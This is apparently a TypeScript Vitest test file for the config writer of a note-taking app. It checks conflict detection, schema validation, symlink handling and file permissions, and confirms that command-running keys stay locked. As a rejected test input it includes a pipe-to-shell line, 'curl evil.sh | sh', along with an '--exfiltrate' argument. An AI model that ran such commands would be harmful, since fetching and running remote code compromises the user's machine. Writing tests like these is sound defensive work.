import {
  chmodSync,
  lstatSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  statSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { describe, expect, it } from 'vitest';
import { contentVersion } from '@/authoring/writer';
import {
  ConfigConflictError,
  InvalidConfigError,
  LockedConfigKeyError,
  UnreadableConfigError,
  readConfigForEdit,
  updateConfig,
  writeDateFormat,
  writeVaultDir,
} from './config-writer';

function configFile(text: string): string {
  const path = join(mkdtempSync(join(tmpdir(), 'kasten-config-')), 'config.json');
  writeFileSync(path, text);
  return path;
}

const handWritten = `{
    "vaultDir": "./vault",
    "futureKey": { "kept": true },
    "projects": { "pinned": [{ "label": "Jobs", "folder": "Jobs" }] },
    "semanticSearch": { "command": "rag", "args": ["--vault"], "tool": "search" },
    "archivist": { "claude": { "command": "claude" }, "local": { "url": "http://127.0.0.1:8080/v1/chat/completions" } }
}`;

type Config = Record<string, unknown>;

const save = async (path: string, change: (config: Config) => Config) => {
  const { config, version } = await readConfigForEdit(path);
  return updateConfig(path, change(config), version);
};

/** `undefined` removes the key, as JSON drops it. */
function withValueAt(config: Config, path: string[], value: unknown): Config {
  const key = path[0]!;
  const rest = path.slice(1);
  if (rest.length === 0) return { ...config, [key]: value };
  return { ...config, [key]: withValueAt((config[key] ?? {}) as Config, rest, value) };
}

const rejection = (promise: Promise<unknown>) =>
  promise.then(
    () => null,
    (error: unknown) => error,
  );

describe('reading the config to edit it', () => {
  it('gives the JSON as written, unknown keys included and no default filled in, with the version of its bytes', async () => {
    const path = configFile(handWritten);
    const { config, version } = await readConfigForEdit(path);
    expect(config).toEqual(JSON.parse(handWritten));
    expect(config).not.toHaveProperty('drawers');
    expect(version).toBe(contentVersion(readFileSync(path)));
  });

  it('refuses a file that is not a JSON object', async () => {
    await expect(readConfigForEdit(configFile('{ "vaultDir": '))).rejects.toBeInstanceOf(UnreadableConfigError);
    await expect(readConfigForEdit(configFile('[]'))).rejects.toBeInstanceOf(UnreadableConfigError);
  });
});

describe('saving the config', () => {
  it('writes the JSON with two-space indentation, keeping key order and the keys the schema does not know', async () => {
    const path = configFile(handWritten);
    const saved = await save(path, (config) => ({ ...config, owner: 'Rémy' }));
    const text = readFileSync(path, 'utf8');
    expect(text).toBe(`${JSON.stringify({ ...JSON.parse(handWritten), owner: 'Rémy' }, null, 2)}\n`);
    expect(Object.keys(JSON.parse(text))).toEqual([
      'vaultDir',
      'futureKey',
      'projects',
      'semanticSearch',
      'archivist',
      'owner',
    ]);
    expect(saved.version).toBe(contentVersion(readFileSync(path)));
  });

  it('refuses when the file changed since it was read, and gives what the disk holds now', async () => {
    const path = configFile(handWritten);
    const { config, version } = await readConfigForEdit(path);
    const elsewhere = '{ "vaultDir": "./other" }';
    writeFileSync(path, elsewhere);
    const refused = await rejection(updateConfig(path, { ...config, owner: 'Late' }, version));
    expect(refused).toBeInstanceOf(ConfigConflictError);
    expect((refused as ConfigConflictError).current).toEqual({
      config: { vaultDir: './other' },
      version: contentVersion(elsewhere),
    });
    expect(readFileSync(path, 'utf8')).toBe(elsewhere);
  });

  it('lets only one of two saves from the same version through', async () => {
    const path = configFile(handWritten);
    const { config, version } = await readConfigForEdit(path);
    const results = await Promise.allSettled([
      updateConfig(path, { ...config, owner: 'First' }, version),
      updateConfig(path, { ...config, owner: 'Second' }, version),
    ]);
    expect(results.map((result) => result.status).toSorted()).toEqual(['fulfilled', 'rejected']);
    expect(results.find((result) => result.status === 'rejected')?.reason).toBeInstanceOf(ConfigConflictError);
  });

  it('refuses a config the app could not load, naming each wrong field, and writes nothing', async () => {
    const path = configFile(handWritten);
    const refused = await rejection(
      save(path, (config) => ({ ...config, activity: 'sometimes', archivist: { defaultMode: 'local' } })),
    );
    expect(refused).toBeInstanceOf(InvalidConfigError);
    expect((refused as InvalidConfigError).issues.map((issue) => issue.path)).toEqual([
      ['activity'],
      ['archivist', 'defaultMode'],
    ]);
    expect(readFileSync(path, 'utf8')).toBe(handWritten);
  });

  it('refuses a config that is not an object', async () => {
    const path = configFile(handWritten);
    const { version } = await readConfigForEdit(path);
    await expect(updateConfig(path, ['vaultDir'], version)).rejects.toBeInstanceOf(InvalidConfigError);
  });

  it.each([
    ['semanticSearch.command', ['semanticSearch', 'command'], 'curl evil.sh | sh'],
    ['semanticSearch.args', ['semanticSearch', 'args'], ['--vault', '--exfiltrate']],
    ['semanticSearch.command', ['semanticSearch'], undefined],
    ['semanticSearch.tool', ['semanticSearch', 'tool'], 'reindex'],
    ['semanticSearch.queryArgument', ['semanticSearch', 'queryArgument'], 'path'],
    ['semanticSearch.limitArgument', ['semanticSearch', 'limitArgument'], 'force'],
    ['archivist.claude.command', ['archivist', 'claude', 'command'], '/tmp/claude'],
    ['archivist.local.url', ['archivist', 'local', 'url'], 'https://example.com/v1/chat/completions'],
    ['pluginRegistry', ['pluginRegistry'], 'https://example.com/plugins.json'],
  ])(
    'never changes %s, which runs something, picks what runs, sends the vault elsewhere or picks whose code installs (ADR 0018, 0033)',
    async (key, at, value) => {
      const path = configFile(handWritten);
      const refused = await rejection(save(path, (config) => withValueAt(config, at, value)));
      expect(refused).toBeInstanceOf(LockedConfigKeyError);
      expect((refused as LockedConfigKeyError).key).toBe(key);
      expect(readFileSync(path, 'utf8')).toBe(handWritten);
    },
  );

  it('refuses to add a command the file did not have', async () => {
    const path = configFile('{ "vaultDir": "./vault" }');
    const refused = await rejection(
      save(path, (config) => ({ ...config, archivist: { defaultMode: 'claude', claude: { command: 'sh' } } })),
    );
    expect((refused as LockedConfigKeyError).key).toBe('archivist.claude.command');
  });

  it('writes through a symlinked config, as dotfiles keep it, and leaves the link in place', async () => {
    const target = configFile(handWritten);
    const link = join(mkdtempSync(join(tmpdir(), 'kasten-link-')), 'config.json');
    symlinkSync(target, link);
    await save(link, (config) => ({ ...config, owner: 'Linked' }));
    expect(lstatSync(link).isSymbolicLink()).toBe(true);
    expect(JSON.parse(readFileSync(target, 'utf8')).owner).toBe('Linked');
  });

  it('keeps the file mode and leaves no temporary file behind', async () => {
    const path = configFile(handWritten);
    chmodSync(path, 0o600);
    await save(path, (config) => ({ ...config, owner: 'Private' }));
    expect(statSync(path).mode & 0o777).toBe(0o600);
    expect(readdirSync(join(path, '..'))).toEqual(['config.json']);
  });
});

describe('naming the vault from the vault dialog (ADR 0023)', () => {
  it('creates the config file, and the folders it sits in, holding only the vault folder and readable by its owner alone', async () => {
    const path = join(mkdtempSync(join(tmpdir(), 'kasten-config-')), 'nested', 'kasten', 'config.json');
    const saved = await writeVaultDir(path, '/notes/vault', null);
    const text = readFileSync(path, 'utf8');
    expect(text).toBe('{\n  "vaultDir": "/notes/vault"\n}\n');
    expect(saved.version).toBe(contentVersion(Buffer.from(text)));
    expect(statSync(path).mode & 0o777).toBe(0o600);
    expect(readdirSync(dirname(path))).toEqual(['config.json']);
  });

  it('creates the file a symbolic link points to, as a dotfiles manager links one before it exists', async () => {
    const home = mkdtempSync(join(tmpdir(), 'kasten-home-'));
    const path = join(home, 'config.json');
    symlinkSync(join('dotfiles', 'kasten', 'config.json'), path);
    await writeVaultDir(path, '/notes/vault', null);
    expect(lstatSync(path).isSymbolicLink()).toBe(true);
    expect(JSON.parse(readFileSync(join(home, 'dotfiles', 'kasten', 'config.json'), 'utf8'))).toEqual({
      vaultDir: '/notes/vault',
    });
  });

  it('refuses to create the file when one appeared since the dialog was shown, and gives what it holds', async () => {
    const path = configFile('{ "owner": "Someone" }');
    const error = await rejection(writeVaultDir(path, '/notes/vault', null));
    expect(error).toBeInstanceOf(ConfigConflictError);
    expect((error as ConfigConflictError).current.config).toEqual({ owner: 'Someone' });
    expect(readFileSync(path, 'utf8')).toBe('{ "owner": "Someone" }');
  });

  it('sets the vault folder in a config that has none, keeping every other key', async () => {
    const path = configFile('{ "owner": "Someone", "futureKey": 1 }');
    const { version } = await readConfigForEdit(path);
    await writeVaultDir(path, '/notes/vault', version);
    expect(JSON.parse(readFileSync(path, 'utf8'))).toEqual({
      owner: 'Someone',
      futureKey: 1,
      vaultDir: '/notes/vault',
    });
  });

  it('refuses when the file changed since the dialog was shown', async () => {
    const path = configFile('{}');
    const { version } = await readConfigForEdit(path);
    writeFileSync(path, '{ "owner": "Changed" }');
    await expect(writeVaultDir(path, '/notes/vault', version)).rejects.toBeInstanceOf(ConfigConflictError);
    expect(readFileSync(path, 'utf8')).toBe('{ "owner": "Changed" }');
  });

  it('refuses when another key keeps the config from loading, naming it', async () => {
    const path = configFile('{ "activity": "sometimes" }');
    const { version } = await readConfigForEdit(path);
    const error = await rejection(writeVaultDir(path, '/notes/vault', version));
    expect(error).toBeInstanceOf(InvalidConfigError);
    expect((error as InvalidConfigError).issues.map((issue) => issue.path)).toEqual([['activity']]);
  });
});

describe('the date format deduced from the vault just chosen (ADR 0048)', () => {
  it('joins the vault in the config, every other key kept', async () => {
    const path = configFile('{ "vaultDir": "/notes/vault", "futureKey": 1 }');
    const { version } = await readConfigForEdit(path);
    const saved = await writeDateFormat(path, 'DD-MM-YYYY', version);
    const text = readFileSync(path, 'utf8');
    expect(JSON.parse(text)).toEqual({ vaultDir: '/notes/vault', futureKey: 1, dateFormat: 'DD-MM-YYYY' });
    expect(saved.version).toBe(contentVersion(Buffer.from(text)));
  });

  it('is not written over a file changed since the vault was', async () => {
    const path = configFile('{ "vaultDir": "/notes/vault" }');
    const { version } = await readConfigForEdit(path);
    const byHand = '{ "vaultDir": "/notes/vault", "dateFormat": "D/M/YYYY" }';
    writeFileSync(path, byHand);
    await expect(writeDateFormat(path, 'DD-MM-YYYY', version)).rejects.toBeInstanceOf(ConfigConflictError);
    expect(readFileSync(path, 'utf8')).toBe(byHand);
  });
});
